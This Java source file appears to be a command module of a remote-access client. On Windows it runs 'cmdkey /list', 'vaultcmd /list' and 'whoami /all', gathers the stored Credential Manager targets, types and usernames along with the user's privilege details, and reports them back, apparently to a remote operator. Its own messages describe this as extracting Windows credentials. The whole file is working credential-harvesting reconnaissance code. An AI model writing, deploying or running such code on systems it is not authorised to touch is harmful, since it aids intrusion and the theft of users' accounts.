package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;

import java.io.BufferedReader;
import java.io.InputStreamReader;

public class ClientCommandCredentials extends ClientCommand {

    public ClientCommandCredentials() {
        super("credentials", "credman");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (!System.getProperty("os.name").toLowerCase().contains("win")) {
            msg("> Disponível apenas no Windows.");
            return;
        }

        msg("> Extraindo credenciais do Windows Credential Manager...\n");

        StringBuilder sb = new StringBuilder();
        int count = 0;

        // cmdkey /list
        try {
            Process process = Runtime.getRuntime().exec("cmdkey /list");
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream(), "CP850"));
            String line;
            String currentTarget = null;
            String currentType = null;
            String currentUser = null;

            while ((line = reader.readLine()) != null) {
                line = line.trim();
                if (line.isEmpty()) {
                    if (currentTarget != null) {
                        sb.append("  Alvo: ").append(currentTarget).append("\n");
                        if (currentType != null) sb.append("  Tipo: ").append(currentType).append("\n");
                        if (currentUser != null) sb.append("  Usuário: ").append(currentUser).append("\n");
                        sb.append("  ---\n");
                        count++;
                        currentTarget = null;
                        currentType = null;
                        currentUser = null;
                    }
                    continue;
                }
                if (line.contains("Target:") || line.contains("Alvo:")) {
                    currentTarget = line.substring(line.indexOf(":") + 1).trim();
                } else if (line.contains("Type:") || line.contains("Tipo:")) {
                    currentType = line.substring(line.indexOf(":") + 1).trim();
                } else if (line.contains("User:") || line.contains("Usuário:")) {
                    currentUser = line.substring(line.indexOf(":") + 1).trim();
                }
            }
            if (currentTarget != null) {
                sb.append("  Alvo: ").append(currentTarget).append("\n");
                if (currentType != null) sb.append("  Tipo: ").append(currentType).append("\n");
                if (currentUser != null) sb.append("  Usuário: ").append(currentUser).append("\n");
                sb.append("  ---\n");
                count++;
            }
            process.waitFor();
        } catch (Exception e) {
            sb.append("  Erro ao executar cmdkey: ").append(e.getMessage()).append("\n");
        }

        // vaultcmd /list
        sb.append("\n=== Windows Vault ===\n");
        try {
            Process process = Runtime.getRuntime().exec("vaultcmd /list");
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream(), "CP850"));
            String line;
            while ((line = reader.readLine()) != null) {
                line = line.trim();
                if (!line.isEmpty()) {
                    sb.append("  ").append(line).append("\n");
                }
            }
            process.waitFor();
        } catch (Exception e) {
            sb.append("  Erro ao executar vaultcmd: ").append(e.getMessage()).append("\n");
        }

        // whoami /all for detailed user info
        sb.append("\n=== Informações do Usuário ===\n");
        try {
            Process process = Runtime.getRuntime().exec("whoami /all");
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream(), "CP850"));
            String line;
            while ((line = reader.readLine()) != null) {
                if (!line.trim().isEmpty()) {
                    sb.append("  ").append(line).append("\n");
                }
            }
            process.waitFor();
        } catch (Exception e) {
            sb.append("  Erro: ").append(e.getMessage()).append("\n");
        }

        msg(sb.toString());
        msg("> Total: " + count + " credenciais encontradas no Credential Manager");
    }
}
